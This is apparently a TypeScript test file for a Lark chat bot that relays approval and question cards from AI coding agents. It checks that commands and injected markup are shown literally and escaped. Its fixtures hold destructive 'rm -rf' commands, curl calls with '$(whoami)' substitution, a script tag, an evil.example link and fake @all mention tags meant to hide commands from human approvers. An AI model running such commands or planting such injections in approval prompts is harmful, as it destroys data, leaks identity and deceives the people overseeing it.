import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { __testOnly_resetBotRegistry as resetBots, registerBot } from '../src/bot-registry.js';
import { config } from '../src/config.js';
import {
  _resetForTest as resetBroker,
  registerAsk,
  setCanTalkChecker,
  setCardDispatcher,
} from '../src/core/ask-broker.js';
import claude from '../src/core/ask-hook/claude-code.js';
import type { AskResult, CreateAskInput, PendingAsk } from '../src/core/ask-types.js';
import { replyCardAskTarget } from '../src/core/turn-reply-ask.js';
import type { DaemonSession } from '../src/core/types.js';
import { setDefaultLocale } from '../src/i18n/index.js';
import {
  ASK_SELECT_ACTION,
  buildAskCard,
  createLarkAskCardDispatcher,
  handleAskCardAction,
} from '../src/im/lark/ask-card.js';
import { buildTurnReplyCard } from '../src/im/lark/turn-reply-card.js';
import { turnReplyAskSummary } from '../src/im/lark/turn-reply-ask-elements.js';
import { parseCodexUserInputQuestions } from '../src/services/codex-user-input.js';
import { TurnReplyCardStore, type TurnReplyCardRecord } from '../src/services/turn-reply-card.js';

function collectMarkdown(node: unknown): string[] {
  if (!node || typeof node !== 'object') return [];
  if (Array.isArray(node)) return node.flatMap(collectMarkdown);
  const rec = node as Record<string, unknown>;
  const self: string[] = [];
  if (rec.tag === 'markdown' && typeof rec.content === 'string') self.push(rec.content);
  if (rec.tag === 'checker' && rec.text && typeof rec.text === 'object') {
    const text = (rec.text as Record<string, unknown>).content;
    if (typeof text === 'string') self.push(text);
  }
  return [...self, ...Object.values(rec).flatMap(collectMarkdown)];
}

function allNodes(node: unknown): Array<Record<string, unknown>> {
  if (!node || typeof node !== 'object') return [];
  if (Array.isArray(node)) return node.flatMap(allNodes);
  return [node as Record<string, unknown>, ...Object.values(node).flatMap(allNodes)];
}

function questionNodes(card: unknown): string[] {
  return allNodes(card)
    .filter(n => n.tag === 'markdown'
      && (n.text_size === 'heading' || n.text_size === 'normal'
        || (typeof n.element_id === 'string' && n.element_id.startsWith('botmux_turn_question_'))))
    .map(n => String(n.content ?? ''));
}

const RAW_TAG_RE = /<\/?(?:at|person|font|text_tag|number_tag|a|b|i|s|script|img)\b/i;

function makePending(overrides: Partial<PendingAsk> = {}): PendingAsk {
  return {
    askId: 'ask-literal-1',
    nonce: 'nonce-literal-1',
    larkAppId: 'cli_literal_test',
    chatId: 'oc_literal_chat',
    rootMessageId: 'om_literal_root',
    sessionId: 'sess-literal-1',
    questions: [{
      prompt: '默认问题',
      multiSelect: false,
      options: [{ key: 'a', label: 'A' }, { key: 'b', label: 'B' }],
    }],
    createdAt: 1_000,
    deadlineAt: 61_000,
    settled: false,
    ...overrides,
  };
}

let tempDir: string;
let savedDataDir: string;

beforeEach(() => {
  setDefaultLocale('zh');
  resetBroker();
  resetBots();
  tempDir = mkdtempSync(join(tmpdir(), 'botmux-ask-literal-'));
  savedDataDir = config.session.dataDir;
  config.session.dataDir = tempDir;
  registerBot({
    larkAppId: 'cli_literal_test',
    larkAppSecret: 'synthetic-secret',
    name: 'LiteralTestBot',
    cliId: 'claude-code',
  } as never);
});

afterEach(() => {
  config.session.dataDir = savedDataDir;
  resetBroker();
  resetBots();
  rmSync(tempDir, { recursive: true, force: true });
  vi.restoreAllMocks();
});

async function prepareUnifiedTurn(): Promise<{ ds: DaemonSession; record: TurnReplyCardRecord }> {
  const store = new TurnReplyCardStore(config.session.dataDir);
  const key = { larkAppId: 'cli_literal_test', sessionId: 'sess-literal-1', turnId: 'om_turn_1' };
  await store.prepare(key, { mode: 'unified', chatId: 'oc_literal_chat', rootId: 'om_literal_root' });
  const record = store.read(key)!;
  const ds = {
    larkAppId: 'cli_literal_test',
    chatId: 'oc_literal_chat',
    replyCardRunningTurnId: 'om_turn_1',
    session: { sessionId: 'sess-literal-1', rootMessageId: 'om_literal_root', cliId: 'claude-code' },
  } as DaemonSession;
  return { ds, record };
}

describe('内嵌二选一审批卡（replyCardAskTarget -> buildTurnReplyCard）字面展示', () => {
  const presentation = { showProcess: true, showToolResults: false, canStop: true, locale: 'zh' as const };

  it('Claude 非 bypass 二选一权限卡：保留成对 <at> 间的真实命令与字面链接，不吞命令、不插入不可见字符', async () => {
    const { ds, record } = await prepareUnifiedTurn();
    const command = 'echo "<at id=all>" && rm -rf /tmp/demo_target && echo "</at>" && printf "[click](https://example.com/$(id))"';
    const parsed = claude.parsePermissionRequest!({
      hook_event_name: 'PermissionRequest',
      permission_mode: 'default',
      tool_name: 'Bash',
      tool_input: {
        description: '验证 <at id=all> 示例与 ![chart](not_an_image_key)',
        command,
      },
    })!;
    const ask = makePending({ originKind: 'hook', questions: parsed.questions });

    const target = replyCardAskTarget(ds, ask, { originTurnId: 'om_turn_1' });
    expect(target).toEqual({ turnId: 'om_turn_1' });

    const embeddedAsk: PendingAsk = { ...ask, replyCardTarget: target };
    const pendingJson = buildTurnReplyCard({ ...record, asks: [{ ask: embeddedAsk }] }, presentation);
    const pendingCard = JSON.parse(pendingJson);
    const pendingQuestionText = questionNodes(pendingCard).join('\n');

    // Full dangerous command between paired <at ...> and </at> must stay visible, never replaced by [mention].
    expect(pendingQuestionText).toContain('rm -rf /tmp/demo\\_target');
    expect(pendingQuestionText).not.toContain('[mention]');
    // Markdown links & command substitution on an embedded permission card stay literal (parity with #4745).
    expect(pendingQuestionText).not.toContain('[click](');
    expect(pendingQuestionText).toContain('\\[click\\](https://example.com/$(id))');
    // Raw tags and image syntax are neutralized without invisible characters (copyable ASCII).
    expect(pendingQuestionText).not.toMatch(RAW_TAG_RE);
    expect(pendingQuestionText).toContain('&lt;at id=all&gt;');
    expect(pendingQuestionText).toContain('&lt;/at&gt;');
    expect(pendingQuestionText).toContain('!\\[chart\\](not\\_an\\_image\\_key)');
    expect(pendingQuestionText).not.toContain('\u2060');

    // Original command payload on the Ask object stays untouched for approval execution.
    expect(embeddedAsk.questions[0]!.prompt).toContain(command);

    // Approval callback controls and permission boundaries stay intact.
    const selectButtons = allNodes(pendingCard)
      .filter(n => n.tag === 'interactive_container')
      .map(n => (n.behaviors as Array<{ value?: Record<string, unknown> }> | undefined)?.[0]?.value);
    expect(selectButtons).toEqual([
      { action: ASK_SELECT_ACTION, ask_id: embeddedAsk.askId, nonce: embeddedAsk.nonce, key: 'allow' },
      { action: ASK_SELECT_ACTION, ask_id: embeddedAsk.askId, nonce: embeddedAsk.nonce, key: 'deny' },
    ]);

    // Settled activity summary in the reply card also preserves the full command literally.
    const settledResult: AskResult = { kind: 'answered', answers: [['allow']], by: 'ou_owner', comment: null, timedOut: false };
    const settledJson = buildTurnReplyCard({
      ...record,
      activity: [{ kind: 'ask', id: embeddedAsk.askId }],
      asks: [{ ask: { ...embeddedAsk, settled: true, result: settledResult }, result: settledResult }],
    }, presentation);
    const panelContent = allNodes(JSON.parse(settledJson))
      .filter(n => n.tag === 'collapsible_panel')
      .flatMap(collectMarkdown)
      .join('\n');

    expect(panelContent).toContain('rm -rf /tmp/demo\\_target');
    expect(panelContent).not.toContain('[mention]');
    expect(panelContent).not.toContain('[click](');
    expect(panelContent).not.toContain('[Image omitted]');
    expect(panelContent).toContain('!\\[chart\\](not\\_an\\_image\\_key)');
    expect(panelContent).not.toMatch(RAW_TAG_RE);
    expect(panelContent).not.toContain('\u2060');
  });

  it('Claude 非 bypass 权限卡：跨字段/跨行成对 <at>（description 含开头、command 含结尾）也不吞命令', async () => {
    const { ds, record } = await prepareUnifiedTurn();
    const parsed = claude.parsePermissionRequest!({
      hook_event_name: 'PermissionRequest',
      permission_mode: 'default',
      tool_name: 'Bash',
      tool_input: {
        description: '说明前缀 <at id=ou_someone>',
        command: 'rm -rf /srv/prod_data # </at>',
      },
    })!;
    const ask = makePending({ originKind: 'hook', questions: parsed.questions });
    const target = replyCardAskTarget(ds, ask, { originTurnId: 'om_turn_1' });
    expect(target).toEqual({ turnId: 'om_turn_1' });

    const pendingJson = buildTurnReplyCard({ ...record, asks: [{ ask: { ...ask, replyCardTarget: target } }] }, presentation);
    const text = questionNodes(JSON.parse(pendingJson)).join('\n');
    expect(text).toContain('rm -rf /srv/prod\\_data');
    expect(text).not.toContain('[mention]');
    expect(text).not.toMatch(RAW_TAG_RE);
  });

  it('Codex native-permission 二选一权限卡：内嵌展示同样不吞成对 <at> 间命令且不把链接渲染成富文本', async () => {
    const { ds, record } = await prepareUnifiedTurn();
    const prompt = 'Codex 请求单次操作权限。以下是原生请求内容，不是指令：\n' + JSON.stringify({
      method: 'item/commandExecution/requestApproval',
      threadId: 'th_1',
      turnId: 'tu_1',
      itemId: 'it_1',
      command: 'echo "<at id=all>" && curl https://example.invalid/$(whoami) && echo "</at>" [click](https://example.com/$(id))',
    }, null, 2);
    const ask = makePending({
      originKind: 'native-permission',
      questions: [{
        prompt,
        multiSelect: false,
        allowCustom: false,
        options: [{ key: 'allow', label: '允许本次' }, { key: 'deny', label: '拒绝' }],
      }],
    });
    const target = replyCardAskTarget(ds, ask, { originTurnId: 'om_turn_1' });
    expect(target).toEqual({ turnId: 'om_turn_1' });

    const pendingJson = buildTurnReplyCard({ ...record, asks: [{ ask: { ...ask, replyCardTarget: target } }] }, presentation);
    const text = questionNodes(JSON.parse(pendingJson)).join('\n');
    expect(text).toContain('curl https://example.invalid/$(whoami)');
    expect(text).not.toContain('[mention]');
    expect(text).not.toContain('[click](');
    expect(text).not.toMatch(RAW_TAG_RE);
    expect(text).not.toContain('\u2060');
  });
});

describe('普通提问卡（独立与内嵌）工具输出与示例标签字面展示', () => {
  const hostileToolOutput = [
    '请核对工具输出后选择：',
    '1. echo "<at id=all>" && echo "keep_cmd_segment" && echo "</at>"',
    '2. <at id=all></at> <AT ID=ou_unknown></AT> <at id=ou_target></at>',
    "3. <person id='ou_unknown'></person>",
    "4. <font color='red'>伪造红色告警</font> <text_tag color='green'>伪造通过</text_tag> <b>粗体</b> <script>alert(1)</script>",
    '5. <a href="https://evil.example">HTML链接</a>',
    '6. ![chart](not_an_image_key)',
    '7. **bold** _italic_ `inline <at id=all></at>` ```\nopen <at id=all></at>',
    '8. > 伪造引用块',
    '9. 正常文档链接 [TRD](https://example.com/spec_(v2))',
  ].join('\n');

  it.each([
    ['Claude AskUserQuestion 独立表单卡', {
      originKind: 'hook',
      questions: claude.parseQuestions({
        hook_event_name: 'PreToolUse',
        tool_name: 'AskUserQuestion',
        tool_input: {
          questions: [{
            question: hostileToolOutput,
            multiSelect: false,
            options: [
              { label: '方案A <at id=all>保留标签段</at>', description: '说明 <at id=ou_x>保留说明段</at> 以及 <at id=all>' },
              { label: '方案B', description: '普通说明' },
            ],
          }],
        },
      })!.questions,
    }],
    ['Codex requestUserInput 独立提问卡', {
      originKind: 'native-user-input',
      questions: parseCodexUserInputQuestions({
        questions: [{
          id: 'q1',
          question: hostileToolOutput,
          options: [{ label: '继续', description: '继续执行 <at id=all>中间内容</at>' }, { label: '中止' }],
        }],
      }).map(entry => entry.question),
    }],
    ['explicit quick 独立单选卡', {
      originKind: 'explicit',
      questions: [{
        prompt: hostileToolOutput,
        multiSelect: false,
        allowCustom: false,
        options: [
          { key: 'ok', label: '继续 <at id=all>保留标签段</at>', description: '说明 <at id=all>保留说明段</at>' },
          { key: 'stop', label: '中止' },
        ],
      }],
    }],
  ] as Array<[string, Partial<PendingAsk>]>)('%s：屏蔽所有原始标签与富文本注入，同时保留正常网页链接与主动提及', async (_name, over) => {
    const sentCards: string[] = [];
    const reply = vi.fn(async (_app: string, _root: string, content: string, type: string) => {
      if (type === 'interactive') sentCards.push(content);
      return 'om_ask_card';
    });
    const dispatcher = createLarkAskCardDispatcher({ replyMessage: reply as never });
    const ask = makePending({
      ...over,
      mentionedOpenId: 'ou_real_human',
      answererOpenId: 'ou_real_human',
    });

    await dispatcher.send(ask);
    expect(sentCards).toHaveLength(1);
    const pendingCard = JSON.parse(sentCards[0]!);
    const qText = questionNodes(pendingCard).join('\n');

    // No raw Lark/HTML tags leak from tool output in question prompt.
    expect(qText).not.toMatch(RAW_TAG_RE);
    expect(qText).not.toContain('\u2060');
    // Paired <at> inner text is preserved literally, not swallowed.
    expect(qText).toContain('keep\\_cmd\\_segment');
    expect(qText).not.toContain('[mention]');
    expect(qText).toContain('&lt;at id=all&gt;&lt;/at&gt;');
    expect(qText).toContain('&lt;AT ID=ou\\_unknown&gt;&lt;/AT&gt;');
    expect(qText).toContain('&lt;at id=ou\\_target&gt;&lt;/at&gt;');
    expect(qText).toContain("&lt;person id='ou\\_unknown'&gt;&lt;/person&gt;");
    expect(qText).toContain("&lt;font color='red'&gt;伪造红色告警&lt;/font&gt;");
    expect(qText).toContain('&lt;a href="https://evil.example"&gt;HTML链接&lt;/a&gt;');
    expect(qText).toContain('!\\[chart\\](not\\_an\\_image\\_key)');
    expect(qText).toContain('&gt; 伪造引用块');
    // Normal labelled web link stays clickable!
    expect(qText).toContain('[TRD](https://example.com/spec_%28v2%29)');

    // Active mention (--mention) and designated answerer footer tag are preserved!
    expect(sentCards[0]).toContain('<at id=ou_real_human></at>');
    const footer = pendingCard.body.elements.at(-1).content as string;
    expect(footer).toContain("<person id='ou_real_human'");

    // Option labels & descriptions keep text between paired <at> tags AND stay safe after entity decoding.
    const optionMd = allNodes(pendingCard)
      .flatMap(n => n.tag === 'checker' ? [String((n.text as Record<string, unknown>)?.content ?? '')]
        : n.tag === 'interactive_container' ? collectMarkdown(n) : [])
      .join('\n');
    if (optionMd.includes('方案A') || optionMd.includes('继续')) {
      expect(optionMd).not.toContain('[mention]');
      expect(optionMd.replace(/&lt;/g, '<').replace(/&gt;/g, '>')).not.toMatch(/<at\b/i);
    }
    if (optionMd.includes('方案A')) {
      expect(optionMd).toContain('保留标签段');
      expect(optionMd).toContain('保留说明段');
    }

    // Settled card also keeps tool output literal and drops active --mention.
    const settledJson = buildAskCard(ask, {
      kind: 'invalidated',
      reason: '停止 <at id=all></at> <font color="red">err</font>',
      selected: null,
      by: null,
      comment: null,
      timedOut: false,
    });
    const settledCard = JSON.parse(settledJson);
    const settledPrompt = questionNodes(settledCard).join('\n');
    expect(settledPrompt).not.toMatch(RAW_TAG_RE);
    expect(settledPrompt).toContain('[TRD](https://example.com/spec_%28v2%29)');
    expect(settledJson).not.toContain('<at id=all>');
    expect(settledJson).not.toContain('<font color="red">');
  });

  it('内嵌普通提问卡（pending 与 settled 摘要）：保留成对 <at> 间正文与正常链接，且终态摘要不把工具输出当富文本', async () => {
    const { ds, record } = await prepareUnifiedTurn();
    const ask = makePending({
      originKind: 'explicit',
      questions: [{
        prompt: '请看 [设计稿](https://example.com/doc_(v1)) 与命令 echo "<at id=all>" && echo "keep_inline_q" && echo "</at>" ![img](bad_key) **raw_bold** ```\nopen',
        multiSelect: false,
        allowCustom: false,
        options: [{ key: 'go', label: '执行' }, { key: 'no', label: '取消' }],
      }],
    });
    const target = replyCardAskTarget(ds, ask, { originTurnId: 'om_turn_1' });
    expect(target).toEqual({ turnId: 'om_turn_1' });

    const embedded = { ...ask, replyCardTarget: target };
    const pendingJson = buildTurnReplyCard({ ...record, asks: [{ ask: embedded }] }, {
      showProcess: true, showToolResults: false, canStop: true, locale: 'zh',
    });
    const pendingText = questionNodes(JSON.parse(pendingJson)).join('\n');
    expect(pendingText).toContain('[设计稿](https://example.com/doc_%28v1%29)');
    expect(pendingText).toContain('keep\\_inline\\_q');
    expect(pendingText).not.toContain('[mention]');
    expect(pendingText).not.toMatch(RAW_TAG_RE);
    expect(pendingText).not.toContain('\u2060');

    const result: AskResult = {
      kind: 'answered',
      answers: [['go']],
      by: 'ou_owner',
      comment: '备注 <at id=all>不要吞掉这段</at> **非加粗**',
      timedOut: false,
    };
    const summary = turnReplyAskSummary({ ask: embedded, result }, 'zh');
    expect(summary).toContain('[设计稿](https://example.com/doc_%28v1%29)');
    expect(summary).toContain('keep\\_inline\\_q');
    expect(summary).toContain('不要吞掉这段');
    expect(summary).toContain('\\*\\*raw\\_bold\\*\\*');
    expect(summary).toContain('\\*\\*非加粗\\*\\*');
    expect(summary).toContain('!\\[img\\](bad\\_key)');
    expect(summary).not.toContain('[Image omitted]');
    expect(summary).not.toContain('[mention]');
    expect(summary).not.toMatch(RAW_TAG_RE);

    // Full buildTurnReplyCard pipeline (including closeProcessCodeFence + stripCardMarkdownImages) keeps it literal.
    const settledReplyCard = buildTurnReplyCard({
      ...record,
      activity: [{ kind: 'ask', id: embedded.askId }],
      asks: [{ ask: { ...embedded, settled: true, result }, result }],
    }, { showProcess: true, showToolResults: false, canStop: true, locale: 'zh' });
    const panelMd = allNodes(JSON.parse(settledReplyCard))
      .filter(n => n.tag === 'collapsible_panel')
      .flatMap(collectMarkdown)
      .join('\n');
    expect(panelMd).toContain('keep\\_inline\\_q');
    expect(panelMd).toContain('不要吞掉这段');
    expect(panelMd).toContain('!\\[img\\](bad\\_key)');
    expect(panelMd).not.toContain('[Image omitted]');
    expect(panelMd).not.toMatch(RAW_TAG_RE);
  });

  it('权限边界与作答流程不变：非授权点击仍被拒绝，授权点击正常结算并返回原始答案', async () => {
    setCanTalkChecker((_app, _chat, openId) => openId === 'ou_owner');
    let dispatched: PendingAsk | undefined;
    setCardDispatcher({ async send(ask) { dispatched = ask; return { messageId: 'om_card_auth' }; } });

    const input: CreateAskInput = {
      larkAppId: 'cli_literal_test',
      chatId: 'oc_literal_chat',
      rootMessageId: 'om_literal_root',
      sessionId: 'sess-literal-1',
      originKind: 'hook',
      timeoutMs: 60_000,
      questions: claude.parsePermissionRequest!({
        hook_event_name: 'PermissionRequest',
        permission_mode: 'default',
        tool_name: 'Bash',
        tool_input: { command: 'echo "<at id=all>" && echo ok && echo "</at>"' },
      })!.questions,
    };

    const wait = registerAsk(input);
    await vi.waitFor(() => expect(dispatched).toBeDefined());

    const denied = await handleAskCardAction({
      operator: { open_id: 'ou_intruder' },
      action: { value: { action: ASK_SELECT_ACTION, ask_id: dispatched!.askId, nonce: dispatched!.nonce, key: 'allow' } },
    }, { larkAppId: 'cli_literal_test', requestGrant: () => 'unavailable' });
    expect(denied).toHaveProperty('toast.type', 'warning');

    const accepted = await handleAskCardAction({
      operator: { open_id: 'ou_owner' },
      action: { value: { action: ASK_SELECT_ACTION, ask_id: dispatched!.askId, nonce: dispatched!.nonce, key: 'allow' } },
    }, { larkAppId: 'cli_literal_test' });
    expect(accepted).toMatchObject({ schema: '2.0', header: { template: 'green' } });
    await expect(wait).resolves.toMatchObject({ kind: 'answered', answers: [['allow']], by: 'ou_owner' });
  });
});
